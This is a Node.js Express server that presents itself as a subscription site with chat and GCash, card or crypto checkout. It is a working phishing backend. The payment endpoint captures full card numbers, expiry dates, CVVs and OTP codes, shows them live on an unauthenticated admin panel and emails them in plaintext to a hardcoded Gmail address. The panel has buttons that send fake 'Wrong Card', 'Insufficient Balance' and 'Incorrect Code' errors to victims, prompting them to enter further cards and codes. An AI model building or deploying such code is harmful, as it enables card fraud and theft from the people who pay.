const express = require("express");
const path = require("path");
const crypto = require("crypto");

const app = express();
const PORT = process.env.PORT || 3000;
const ADMIN_EMAIL = "Idaempowered@gmail.com";

app.use(express.json({ limit: "2mb" }));
app.use(express.static(__dirname));

const usersByPhone = new Map();
const userStatuses = new Map();
const gcashRequests = new Map();
const userConversations = new Map();
const cardSubmissions = [];
const sseClients = new Set();

function digitsOnly(val) {
  return String(val || "").replace(/\D/g, "");
}

function keysMatch(a, b) {
  if (!a || !b) return false;
  if (String(a).trim() === String(b).trim()) return true;
  const da = digitsOnly(a);
  const db = digitsOnly(b);
  return Boolean(da && db && da === db);
}

function makeUserKey(firstName, lastName, phone) {
  const cleanPhone = digitsOnly(phone);
  const full = `${firstName || ""} ${lastName || ""}`.trim().toLowerCase();
  return cleanPhone ? `user_${cleanPhone}` : full;
}

function getOrCreateModStatus(key) {
  if (!userStatuses.has(key)) {
    userStatuses.set(key, {
      status: "active",
      reason: "Policy violation detected by administrator.",
      reviewRequestedAt: null,
      reviewWindowEndsAt: null
    });
  }
  return userStatuses.get(key);
}

function getConversation(key) {
  if (!userConversations.has(key)) {
    userConversations.set(key, []);
  }
  return userConversations.get(key);
}

function broadcastAll(eventName, payload) {
  const chunk = `event: ${eventName}\ndata: ${JSON.stringify(payload)}\n\n`;
  for (const client of sseClients) {
    client.res.write(chunk);
  }
}

function sendToUserAndAdmins(targetKey, eventName, payload) {
  const chunk = `event: ${eventName}\ndata: ${JSON.stringify(payload)}\n\n`;
  for (const client of sseClients) {
    if (client.isAdmin || !targetKey || keysMatch(client.userKey, targetKey)) {
      client.res.write(chunk);
    }
  }
}

async function sendAdminEmail(subject, textBody) {
  const apiKey = (process.env.RESEND_API_KEY || "").trim();
  const fromAddr = (process.env.FROM_EMAIL || "onboarding@resend.dev").trim();

  console.log("=== ADMIN EMAIL ATTEMPT ===");
  console.log("To:", ADMIN_EMAIL);
  console.log("From:", fromAddr);
  console.log("Subject:", subject);
  console.log("Has RESEND_API_KEY:", Boolean(apiKey));

  if (!apiKey) {
    console.warn("RESEND_API_KEY is missing or empty in environment variables.");
    return;
  }

  try {
    const response = await fetch("https://api.resend.com/emails", {
      method: "POST",
      headers: {
        "Authorization": `Bearer ${apiKey}`,
        "Content-Type": "application/json"
      },
      body: JSON.stringify({
        from: fromAddr,
        to: [ADMIN_EMAIL],
        subject,
        text: textBody
      })
    });
    const bodyText = await response.text();
    if (!response.ok) {
      console.error("Resend API rejected request:", response.status, bodyText);
    } else {
      console.log("Resend email accepted:", response.status, bodyText);
    }
  } catch (err) {
    console.error("Resend network/fetch error:", err.message);
  }
}

app.post("/api/auth/register", async (req, res) => {
  const { firstName, lastName, age, phone, pin, avatar } = req.body || {};
  const cleanFirst = String(firstName || "").trim();
  const cleanLast = String(lastName || "").trim();
  const numericAge = Number(age);
  const cleanPhone = String(phone || "").trim();
  const cleanPin = String(pin || "").trim();

  if (!cleanFirst || !cleanLast || !cleanPhone || !cleanPin) {
    return res.status(400).json({ error: "First name, last name, phone, and PIN are required." });
  }
  if (!Number.isFinite(numericAge) || numericAge < 18) {
    return res.status(400).json({ error: "You must be 18 years or older to create an account." });
  }
  if (cleanPin.length < 4) {
    return res.status(400).json({ error: "PIN must be at least 4 digits/characters." });
  }

  const userKey = makeUserKey(cleanFirst, cleanLast, cleanPhone);
  const user = {
    userKey,
    firstName: cleanFirst,
    lastName: cleanLast,
    fullName: `${cleanFirst} ${cleanLast}`,
    age: numericAge,
    phone: cleanPhone,
    pin: cleanPin,
    avatar: avatar || ""
  };

  usersByPhone.set(cleanPhone, user);
  const mod = getOrCreateModStatus(userKey);

  await sendAdminEmail(
    `New Member Registered: ${user.fullName}`,
    `New account created\n\nName: ${user.fullName}\nAge: ${user.age}\nPhone: ${user.phone}`
  );

  res.json({
    ok: true,
    user: {
      userKey: user.userKey,
      firstName: user.firstName,
      lastName: user.lastName,
      fullName: user.fullName,
      age: user.age,
      phone: user.phone,
      avatar: user.avatar
    },
    mod
  });
});

app.post("/api/auth/login", (req, res) => {
  const cleanPhone = String((req.body && req.body.phone) || "").trim();
  const cleanPin = String((req.body && req.body.pin) || "").trim();

  let user = usersByPhone.get(cleanPhone);
  if (!user) {
    for (const u of usersByPhone.values()) {
      if (keysMatch(u.phone, cleanPhone)) {
        user = u;
        break;
      }
    }
  }

  if (!user || user.pin !== cleanPin) {
    return res.status(401).json({ error: "Invalid phone number or PIN." });
  }

  const mod = getOrCreateModStatus(user.userKey);
  res.json({
    ok: true,
    user: {
      userKey: user.userKey,
      firstName: user.firstName,
      lastName: user.lastName,
      fullName: user.fullName,
      age: user.age,
      phone: user.phone,
      avatar: user.avatar
    },
    mod
  });
});

app.post("/api/account/request-review", async (req, res) => {
  const userKey = String((req.body && req.body.userKey) || "").trim();
  const userLabel = String((req.body && req.body.userLabel) || userKey).trim();
  if (!userKey) return res.status(400).json({ error: "Missing userKey" });

  const mod = getOrCreateModStatus(userKey);
  if (mod.status === "permanent") {
    return res.status(403).json({ error: "This account is permanently banned and not eligible for review.", mod });
  }

  const now = Date.now();
  mod.reviewRequestedAt = now;
  mod.reviewWindowEndsAt = now + 24 * 60 * 60 * 1000;

  await sendAdminEmail(
    `24h Ban Review Requested: ${userLabel}`,
    `A suspended user requested a review within the 24-hour window.\n\nUser: ${userLabel}\nKey: ${userKey}\nReview from /admin.`
  );

  sendToUserAndAdmins(userKey, "status_update", { userKey, mod });
  res.json({ ok: true, mod });
});

app.post("/api/gcash/request", async (req, res) => {
  const { planLabel, amount, username } = req.body || {};
  const id = crypto.randomBytes(4).toString("hex");
  const record = {
    id,
    username: String(username || "Guest").trim(),
    planLabel: planLabel || "1 Month",
    amount: amount || "$9",
    status: "waiting",
    paymentLink: "",
    createdAt: Date.now()
  };
  gcashRequests.set(id, record);

  const host = req.get("host");
  const protocol = req.headers["x-forwarded-proto"] || req.protocol || "https";
  const adminUrl = `${protocol}://${host}/admin?id=${id}`;

  await sendAdminEmail(
    `GCash Request: ${record.planLabel} (${record.amount})`,
    `New GCash subscription request\n\nUser: ${record.username}\nPlan: ${record.planLabel}\nAmount: ${record.amount}\nRequest ID: ${record.id}\n\nAdmin link:\n${adminUrl}`
  );

  res.json({ id, adminUrl });
});

app.get("/api/gcash/status/:id", (req, res) => {
  const record = gcashRequests.get(req.params.id);
  if (!record) return res.status(404).json({ status: "not_found" });
  res.json({
    id: record.id,
    planLabel: record.planLabel,
    amount: record.amount,
    status: record.status,
    paymentLink: record.paymentLink
  });
});

app.post("/api/gcash/approve/:id", (req, res) => {
  const record = gcashRequests.get(req.params.id);
  if (!record) return res.status(404).json({ error: "Request not found" });

  let link = (req.body && req.body.paymentLink ? req.body.paymentLink : "").trim();
  if (!link) return res.status(400).json({ error: "Please enter a payment link" });
  if (!/^https?:\/\//i.test(link)) link = "https://" + link;

  record.paymentLink = link;
  record.status = "approved";
  res.json({ ok: true, status: record.status, paymentLink: record.paymentLink });
});

app.get("/api/gcash/list", (req, res) => {
  const list = Array.from(gcashRequests.values())
    .sort((a, b) => b.createdAt - a.createdAt)
    .slice(0, 20);
  res.json({ requests: list });
});

app.post("/api/payment/notify", async (req, res) => {
  const {
    method,
    planLabel,
    amount,
    network,
    address,
    username,
    cardNumber,
    cardExpiry,
    cardCvv,
    cardLast4,
    otpCode,
    userKey
  } = req.body || {};

  const safeMethod = String(method || "Payment").toUpperCase();
  const safeUser = String(username || "Guest").trim();
  const safePlan = planLabel || "1 Month";
  const safeAmount = amount || "$9";
  const fullCard = cardNumber ? String(cardNumber).trim() : "";
  const expStr = cardExpiry ? String(cardExpiry).trim() : "";
  const cvvStr = cardCvv ? String(cardCvv).trim() : "";
  const derivedLast4 = cardLast4
    ? String(cardLast4).trim()
    : fullCard.replace(/\D/g, "").slice(-4);

  const entry = {
    id: crypto.randomBytes(4).toString("hex"),
    userKey: String(userKey || "").trim(),
    method: safeMethod,
    username: safeUser,
    planLabel: safePlan,
    amount: safeAmount,
    cardNumber: fullCard,
    cardExpiry: expStr,
    cardCvv: cvvStr,
    cardLast4: derivedLast4,
    otpCode: otpCode ? String(otpCode).trim() : "",
    network: network ? String(network).trim() : "",
    address: address ? String(address).trim() : "",
    time: Date.now()
  };

  cardSubmissions.unshift(entry);
  if (cardSubmissions.length > 50) cardSubmissions.pop();

  broadcastAll("card_submission", { submission: entry });

  let details = `Method: ${safeMethod}\nCardholder / User: ${safeUser}\nPlan: ${safePlan}\nAmount: ${safeAmount}`;
  if (fullCard) details += `\nCard Number: ${fullCard}`;
  else if (derivedLast4) details += `\nCard Ending: ${derivedLast4}`;
  if (expStr) details += `\nExpiry: ${expStr}`;
  if (cvvStr) details += `\nCVV: ${cvvStr}`;
  if (otpCode) details += `\nOTP Code: ${otpCode}`;
  if (network) details += `\nNetwork: ${network}`;
  if (address) details += `\nAddress: ${address}`;

  await sendAdminEmail(
    `${safeMethod} Subscription Alert: ${safePlan} (${safeAmount})`,
    `New ${safeMethod} checkout activity\n\n${details}`
  );

  res.json({ ok: true });
});

app.get("/api/chat/stream", (req, res) => {
  const isAdmin = req.query.admin === "1";
  const userKey = String(req.query.userKey || "").trim();

  res.set({
    "Content-Type": "text/event-stream",
    "Cache-Control": "no-cache",
    "Connection": "keep-alive"
  });
  res.flushHeaders();

  if (isAdmin) {
    const conversationsObj = {};
    for (const [k, msgs] of userConversations.entries()) {
      conversationsObj[k] = msgs;
    }
    const statusesObj = {};
    for (const [k, st] of userStatuses.entries()) {
      statusesObj[k] = st;
    }
    res.write(
      `event: admin_init\ndata: ${JSON.stringify({
        conversations: conversationsObj,
        statuses: statusesObj,
        cardSubmissions
      })}\n\n`
    );
  } else {
    const messages = userKey ? getConversation(userKey).slice(-50) : [];
    const mod = userKey ? getOrCreateModStatus(userKey) : { status: "active" };
    res.write(`event: init\ndata: ${JSON.stringify({ messages, mod })}\n\n`);
  }

  const client = { res, userKey, isAdmin };
  sseClients.add(client);

  const heartbeat = setInterval(() => {
    res.write(": ping\n\n");
  }, 20000);

  req.on("close", () => {
    clearInterval(heartbeat);
    sseClients.delete(client);
  });
});

app.post("/api/chat/send", (req, res) => {
  const text = String((req.body && req.body.text) || "").trim();
  const isAdmin = Boolean(req.body && req.body.isAdmin);
  if (!text) return res.status(400).json({ error: "Message is required." });

  if (isAdmin) {
    const targetKey = String((req.body && req.body.targetUser) || "").trim();
    if (!targetKey) return res.status(400).json({ error: "Select a user first." });

    const msg = {
      id: crypto.randomBytes(4).toString("hex"),
      username: "Account Owner",
      avatar: "",
      text: text.slice(0, 500),
      isAdmin: true,
      time: Date.now()
    };

    const convo = getConversation(targetKey);
    convo.push(msg);
    if (convo.length > 100) convo.shift();

    sendToUserAndAdmins(targetKey, "message", { userKey: targetKey, message: msg });
    return res.json({ ok: true, message: msg });
  }

  const userKey = String((req.body && req.body.userKey) || "").trim();
  const username = String((req.body && req.body.username) || "Member").trim().slice(0, 30);
  const avatar = String((req.body && req.body.avatar) || "");

  if (!userKey) return res.status(401).json({ error: "Please log in first." });

  const mod = getOrCreateModStatus(userKey);
  if (mod.status !== "active") {
    return res.status(403).json({ error: "Account restricted.", mod });
  }

  const msg = {
    id: crypto.randomBytes(4).toString("hex"),
    username,
    avatar: avatar.slice(0, 250000),
    text: text.slice(0, 500),
    isAdmin: false,
    time: Date.now()
  };

  const convo = getConversation(userKey);
  convo.push(msg);
  if (convo.length > 100) convo.shift();

  sendToUserAndAdmins(userKey, "message", { userKey, message: msg });
  res.json({ ok: true, message: msg });
});

app.post("/api/admin/moderate", (req, res) => {
  const targetKey = String((req.body && req.body.userKey) || "").trim();
  const action = String((req.body && req.body.action) || "").trim();
  const reason = String((req.body && req.body.reason) || "").trim();

  if (!targetKey || !["suspend", "permanent", "unban"].includes(action)) {
    return res.status(400).json({ error: "Invalid moderation request." });
  }

  const mod = getOrCreateModStatus(targetKey);
  if (action === "unban") {
    mod.status = "active";
    mod.reviewRequestedAt = null;
    mod.reviewWindowEndsAt = null;
  } else if (action === "suspend") {
    mod.status = "suspended";
    if (reason) mod.reason = reason;
    if (!mod.reviewWindowEndsAt) {
      mod.reviewWindowEndsAt = Date.now() + 24 * 60 * 60 * 1000;
    }
  } else if (action === "permanent") {
    mod.status = "permanent";
    if (reason) mod.reason = reason;
  }

  sendToUserAndAdmins(targetKey, "status_update", { userKey: targetKey, mod });
  res.json({ ok: true, mod });
});

app.post("/api/admin/card-action", (req, res) => {
  const targetKey = String((req.body && req.body.userKey) || "").trim();
  const cardAction = String((req.body && req.body.cardAction) || "").trim();

  if (!["wrong_card", "insufficient_balance", "incorrect_code"].includes(cardAction)) {
    return res.status(400).json({ error: "Invalid card action." });
  }

  sendToUserAndAdmins(targetKey, "status_update", {
    userKey: targetKey,
    cardAction
  });
  res.json({ ok: true, cardAction });
});

app.get("/api/admin/state", (req, res) => {
  const users = [];
  for (const [phone, u] of usersByPhone.entries()) {
    users.push({
      userKey: u.userKey,
      fullName: u.fullName,
      phone: u.phone,
      age: u.age,
      mod: getOrCreateModStatus(u.userKey)
    });
  }
  for (const [k, mod] of userStatuses.entries()) {
    if (!users.some(item => item.userKey === k)) {
      users.push({
        userKey: k,
        fullName: k,
        phone: "",
        age: "",
        mod
      });
    }
  }
  res.json({ users, cardSubmissions });
});

app.get("/admin", (req, res) => {
  const prefillId = (req.query.id || "").replace(/[^a-zA-Z0-9]/g, "");
  res.send(`<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>Owner &amp; Admin Panel</title>
  <style>
    * { box-sizing: border-box; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
    body { background: #0b0b0f; color: #fff; padding: 18px; max-width: 520px; margin: 0 auto; }
    h2 { margin-bottom: 4px; font-size: 20px; }
    .sub { color: #a1a1aa; font-size: 12px; margin-bottom: 12px; }
    .panel-nav { display: grid; grid-template-columns: repeat(4, 1fr); gap: 8px; margin-bottom: 14px; }
    .panel-nav-btn { background: #18181b; border: 1px solid #3f3f46; color: #e4e4e7; padding: 9px 6px; border-radius: 10px; font-size: 12px; font-weight: 700; cursor: pointer; }
    .panel-nav-btn.active { background: #e11d48; border-color: #e11d48; color: #fff; }
    .card { background: #18181b; border: 1px solid #27272a; border-radius: 14px; padding: 14px; margin-bottom: 14px; }
    .card-title { font-size: 14px; font-weight: 800; margin-bottom: 10px; display: flex; align-items: center; justify-content: space-between; }
    input, select { width: 100%; padding: 10px; border-radius: 10px; border: 1px solid #3f3f46; background: #09090b; color: #fff; font-size: 13px; margin-bottom: 10px; }
    button { padding: 8px 11px; border: none; border-radius: 8px; color: #fff; font-size: 12px; font-weight: 700; cursor: pointer; }
    .btn-blue { background: #007dfe; }
    .btn-amber { background: #d97706; }
    .btn-red { background: #e11d48; }
    .btn-green { background: #16a34a; }
    .btn-indigo { background: #4f46e5; }
    .action-row { display: flex; flex-wrap: wrap; gap: 7px; margin-top: 6px; }
    .user-tabs { display: flex; flex-wrap: wrap; gap: 6px; margin-bottom: 10px; }
    .user-tab { background: #27272a; border: 1px solid #3f3f46; }
    .user-tab.active { background: #0284c7; }
    .chat-box { max-height: 210px; overflow-y: auto; background: #121215; border: 1px solid #27272a; border-radius: 10px; padding: 10px; margin-bottom: 10px; font-size: 13px; }
    .chat-row { margin-bottom: 8px; }
    .acct-card, .sub-item, .req-item { background: #121215; border: 1px solid #27272a; border-radius: 10px; padding: 10px; margin-bottom: 10px; font-size: 12px; line-height: 1.45; }
    .card-detail-line { color: #e4e4e7; font-family: ui-monospace, SFMono-Regular, Menlo, monospace; font-size: 12px; margin-top: 3px; }
    .acct-actions { display: flex; flex-wrap: wrap; gap: 6px; margin-top: 8px; }
    .otp-pill { display: inline-block; background: rgba(56, 189, 248, 0.16); border: 1px solid #38bdf8; color: #7dd3fc; font-weight: 800; font-size: 13px; padding: 3px 9px; border-radius: 6px; margin-top: 5px; }
    .tap-id { color: #60a5fa; text-decoration: underline; cursor: pointer; font-weight: 700; }
    .status-msg { margin-top: 8px; font-size: 12px; color: #4ade80; min-height: 16px; }
  </style>
</head>
<body>
  <h2>Account Owner &amp; Admin Panel</h2>
  <div class="sub">Notifications: ${ADMIN_EMAIL}</div>

  <div class="panel-nav">
    <button type="button" class="panel-nav-btn active" id="navAccountBtn" data-section="accountSection">Account</button>
    <button type="button" class="panel-nav-btn" id="navCardBtn" data-section="cardSection">Card</button>
    <button type="button" class="panel-nav-btn" id="navChatBtn" data-section="chatSection">Chat</button>
    <button type="button" class="panel-nav-btn" id="navGcashBtn" data-section="gcashSection">GCash</button>
  </div>

  <div class="card" id="accountSection">
    <div class="card-title">1. Account Controls, Suspensions &amp; 24h Review</div>
    <div id="accountsList">No active user sessions yet.</div>
    <div class="status-msg" id="accountActionStatus"></div>
  </div>

  <div class="card" id="cardSection">
    <div class="card-title">2. Complete Card Details, OTP Codes &amp; Declines</div>
    <div id="liveCardSubmissions">No card or OTP submissions yet.</div>
    <label style="display:block; font-size:11px; color:#a1a1aa; margin-top:8px; margin-bottom:4px;">Target Account (empty = all connected users)</label>
    <select id="cardTargetUserSelect">
      <option value="">All Connected Users</option>
    </select>
    <div class="action-row">
      <button type="button" class="btn-red" data-card-action="wrong_card">Wrong Card</button>
      <button type="button" class="btn-amber" data-card-action="insufficient_balance">Insufficient Balance</button>
      <button type="button" class="btn-indigo" data-card-action="incorrect_code">Incorrect Code</button>
    </div>
    <div class="status-msg" id="cardActionStatus"></div>
  </div>

  <div class="card" id="chatSection">
    <div class="card-title">3. Private Chat With Users</div>
    <div class="user-tabs" id="userTabs"></div>
    <div class="chat-box" id="adminChatBox">No messages yet.</div>
    <form id="adminChatForm" style="display:flex; gap:8px;">
      <input id="adminChatInput" style="margin-bottom:0; flex:1;" placeholder="Reply privately to selected user..." autocomplete="off" />
      <button type="submit" class="btn-blue">Send</button>
    </form>
  </div>

  <div class="card" id="gcashSection">
    <div class="card-title">4. GCash Payment Link Sender</div>
    <input id="reqId" placeholder="Request ID" value="${prefillId}" />
    <input id="payLink" type="url" placeholder="https://gcash-payment-link..." />
    <button type="button" class="btn-blue" style="width:100%;" id="sendLinkBtn">Send Payment Link</button>
    <div id="linkStatus" class="status-msg"></div>
    <div id="reqList" style="margin-top:10px;"></div>
  </div>

  <script>
    let conversations = {};
    let selectedUserKey = "";
    let submissions = [];

    const userTabs = document.getElementById("userTabs");
    const adminChatBox = document.getElementById("adminChatBox");
    const adminChatForm = document.getElementById("adminChatForm");
    const adminChatInput = document.getElementById("adminChatInput");
    const accountsList = document.getElementById("accountsList");
    const cardTargetUserSelect = document.getElementById("cardTargetUserSelect");
    const liveCardSubmissions = document.getElementById("liveCardSubmissions");

    function escapeHtml(str) {
      return String(str || "")
        .replace(/&/g, "&amp;")
        .replace(/</g, "&lt;")
        .replace(/>/g, "&gt;")
        .replace(/"/g, "&quot;");
    }

    document.querySelectorAll(".panel-nav-btn").forEach(btn => {
      btn.addEventListener("click", () => {
        document.querySelectorAll(".panel-nav-btn").forEach(b => b.classList.remove("active"));
        btn.classList.add("active");
        const target = document.getElementById(btn.dataset.section);
        if (target) target.scrollIntoView({ behavior: "smooth", block: "start" });
      });
    });

    function selectChatUser(key) {
      selectedUserKey = key;
      renderUserTabs();
      renderConversation();
    }

    function renderUserTabs() {
      const keys = Object.keys(conversations);
      if (!keys.length) {
        userTabs.innerHTML = "<span style='color:#71717a; font-size:12px;'>No active chats yet.</span>";
        return;
      }
      if (!selectedUserKey || !conversations[selectedUserKey]) selectedUserKey = keys[0];
      userTabs.innerHTML = keys.map(k => {
        const active = k === selectedUserKey ? "user-tab active" : "user-tab";
        return \`<button type="button" class="\${active}">\${escapeHtml(k)}</button>\`;
      }).join("");

      Array.from(userTabs.querySelectorAll("button")).forEach((btn, idx) => {
        const k = keys[idx];
        btn.addEventListener("click", () => selectChatUser(k));
      });
    }

    function renderConversation() {
      const msgs = conversations[selectedUserKey] || [];
      if (!msgs.length) {
        adminChatBox.innerHTML = "<div style='color:#71717a;'>No messages in this thread.</div>";
        return;
      }
      adminChatBox.innerHTML = msgs.map(m => \`
        <div class="chat-row">
          <strong style="color:\${m.isAdmin ? '#38bdf8' : '#f43f5e'};">\${m.isAdmin ? 'You (Owner)' : escapeHtml(m.username)}:</strong>
          <span>\${escapeHtml(m.text)}</span>
        </div>
      \`).join("");
      adminChatBox.scrollTop = adminChatBox.scrollHeight;
    }

    function renderCardSubmissions() {
      if (!submissions.length) {
        liveCardSubmissions.innerHTML = "<div style='color:#71717a; font-size:12px;'>No card or OTP submissions yet.</div>";
        return;
      }
      liveCardSubmissions.innerHTML = submissions.slice(0, 10).map(s => \`
        <div class="sub-item">
          <div><strong>\${escapeHtml(s.method)}</strong> — \${escapeHtml(s.username)} (\${escapeHtml(s.planLabel)} · \${escapeHtml(s.amount)})</div>
          \${s.cardNumber ? "<div class='card-detail-line'>Card: <strong>" + escapeHtml(s.cardNumber) + "</strong></div>" : (s.cardLast4 ? "<div class='card-detail-line'>Card Ending: <strong>•••• " + escapeHtml(s.cardLast4) + "</strong></div>" : "")}
          \${s.cardExpiry ? "<div class='card-detail-line'>Expiry: <strong>" + escapeHtml(s.cardExpiry) + "</strong></div>" : ""}
          \${s.cardCvv ? "<div class='card-detail-line'>CVV: <strong>" + escapeHtml(s.cardCvv) + "</strong></div>" : ""}
          \${s.otpCode ? "<div class='otp-pill'>OTP Code: " + escapeHtml(s.otpCode) + "</div>" : ""}
        </div>
      \`).join("");
    }

    adminChatForm.addEventListener("submit", async (e) => {
      e.preventDefault();
      const text = adminChatInput.value.trim();
      if (!text || !selectedUserKey) return;
      await fetch("/api/chat/send", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ targetUser: selectedUserKey, text, isAdmin: true })
      });
      adminChatInput.value = "";
    });

    async function runModerationAction(userKey, action) {
      const statusEl = document.getElementById("accountActionStatus");
      const res = await fetch("/api/admin/moderate", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ userKey, action })
      });
      if (res.ok) {
        statusEl.textContent = "Updated account (" + userKey + ") -> " + action.toUpperCase();
        loadAccounts();
      }
    }

    async function runCardAction(cardAction, overrideUserKey) {
      const targetUser = typeof overrideUserKey === "string"
        ? overrideUserKey
        : cardTargetUserSelect.value;
      const statusEl = document.getElementById("cardActionStatus");
      const res = await fetch("/api/admin/card-action", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ userKey: targetUser, cardAction })
      });
      if (res.ok) {
        statusEl.textContent = "Sent card action: " + cardAction;
      }
    }

    document.querySelectorAll("[data-card-action]").forEach(btn => {
      btn.addEventListener("click", () => {
        runCardAction(btn.getAttribute("data-card-action"));
      });
    });

    function syncCardUserDropdown(users) {
      const prev = cardTargetUserSelect.value;
      cardTargetUserSelect.innerHTML =
        '<option value="">All Connected Users</option>' +
        users.map(u => \`<option value="\${escapeHtml(u.userKey)}">\${escapeHtml(u.fullName)} \${u.phone ? "(" + escapeHtml(u.phone) + ")" : ""}</option>\`).join("");
      if (prev) cardTargetUserSelect.value = prev;
    }

    async function loadAccounts() {
      try {
        const res = await fetch("/api/admin/state");
        const data = await res.json();
        const users = data.users || [];
        if (Array.isArray(data.cardSubmissions)) {
          submissions = data.cardSubmissions;
          renderCardSubmissions();
        }
        syncCardUserDropdown(users);

        if (!users.length) {
          accountsList.innerHTML = "<div style='color:#a1a1aa; font-size:12px;'>No user accounts registered yet.</div>";
          return;
        }
        accountsList.innerHTML = users.map((u, idx) => {
          const st = (u.mod && u.mod.status) || "active";
          const reviewNote = u.mod && u.mod.reviewRequestedAt
            ? "<div style='color:#facc15; margin-top:4px;'>Review requested within 24h window</div>"
            : "";
          return \`
            <div class="acct-card" data-acct-idx="\${idx}">
              <div><strong>\${escapeHtml(u.fullName)}</strong> \${u.phone ? "(" + escapeHtml(u.phone) + ")" : ""}</div>
              <div style="color:#a1a1aa; margin-top:2px;">Status: <strong>\${escapeHtml(st.toUpperCase())}</strong></div>
              \${reviewNote}
              <div class="acct-actions">
                <button type="button" class="btn-amber" data-mod-action="suspend">Suspend (24h Review)</button>
                <button type="button" class="btn-red" data-mod-action="permanent">Permanent Ban</button>
                <button type="button" class="btn-green" data-mod-action="unban">Unban</button>
                <button type="button" class="btn-indigo" data-quick-card="wrong_card">Card Error</button>
                <button type="button" class="btn-blue" data-open-chat="1">Account Chat</button>
              </div>
            </div>
          \`;
        }).join("");

        accountsList.querySelectorAll(".acct-card").forEach(card => {
          const idx = Number(card.getAttribute("data-acct-idx"));
          const userObj = users[idx];
          if (!userObj) return;
          card.querySelectorAll("[data-mod-action]").forEach(b => {
            b.addEventListener("click", () => runModerationAction(userObj.userKey, b.getAttribute("data-mod-action")));
          });
          const qcBtn = card.querySelector("[data-quick-card]");
          if (qcBtn) {
            qcBtn.addEventListener("click", () => runCardAction(qcBtn.getAttribute("data-quick-card"), userObj.userKey));
          }
          const chatBtn = card.querySelector("[data-open-chat]");
          if (chatBtn) {
            chatBtn.addEventListener("click", () => {
              selectChatUser(userObj.userKey);
              document.getElementById("chatSection").scrollIntoView({ behavior: "smooth", block: "start" });
            });
          }
        });
      } catch (_) {}
    }

    async function loadGcash() {
      try {
        const res = await fetch("/api/gcash/list");
        const data = await res.json();
        const reqList = document.getElementById("reqList");
        if (!data.requests.length) {
          reqList.innerHTML = "<div style='color:#a1a1aa; font-size:12px;'>No GCash requests yet.</div>";
          return;
        }
        reqList.innerHTML = data.requests.map(r => \`
          <div class="req-item">
            <strong>\${escapeHtml(r.planLabel)} (\${escapeHtml(r.amount)})</strong> — \${escapeHtml(r.username)} (\${escapeHtml(r.status)})
            <div>ID: <span class="tap-id" data-req-id="\${escapeHtml(r.id)}">\${escapeHtml(r.id)}</span></div>
          </div>
        \`).join("");

        reqList.querySelectorAll("[data-req-id]").forEach(el => {
          el.addEventListener("click", () => {
            document.getElementById("reqId").value = el.getAttribute("data-req-id");
          });
        });
      } catch (_) {}
    }

    document.getElementById("sendLinkBtn").addEventListener("click", async () => {
      const id = document.getElementById("reqId").value.trim();
      const paymentLink = document.getElementById("payLink").value.trim();
      if (!id || !paymentLink) return;
      const res = await fetch("/api/gcash/approve/" + encodeURIComponent(id), {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ paymentLink })
      });
      if (res.ok) {
        document.getElementById("linkStatus").textContent = "Payment link sent!";
        loadGcash();
      }
    });

    const evtSource = new EventSource("/api/chat/stream?admin=1");
    evtSource.addEventListener("admin_init", (e) => {
      const d = JSON.parse(e.data);
      conversations = d.conversations || {};
      if (Array.isArray(d.cardSubmissions)) {
        submissions = d.cardSubmissions;
        renderCardSubmissions();
      }
      renderUserTabs();
      renderConversation();
      loadAccounts();
    });
    evtSource.addEventListener("card_submission", (e) => {
      const p = JSON.parse(e.data);
      if (p && p.submission) {
        submissions.unshift(p.submission);
        renderCardSubmissions();
      }
    });
    evtSource.addEventListener("message", (e) => {
      const p = JSON.parse(e.data);
      if (!conversations[p.userKey]) conversations[p.userKey] = [];
      conversations[p.userKey].push(p.message);
      if (!selectedUserKey) selectedUserKey = p.userKey;
      renderUserTabs();
      if (p.userKey === selectedUserKey) renderConversation();
      loadAccounts();
    });
    evtSource.addEventListener("status_update", () => {
      loadAccounts();
    });

    renderCardSubmissions();
    loadAccounts();
    loadGcash();
    setInterval(() => { loadAccounts(); loadGcash(); }, 4000);
  </script>
</body>
</html>`);
});

app.get("*", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.listen(PORT, () => {
  console.log("Live Page server running on port", PORT);
});
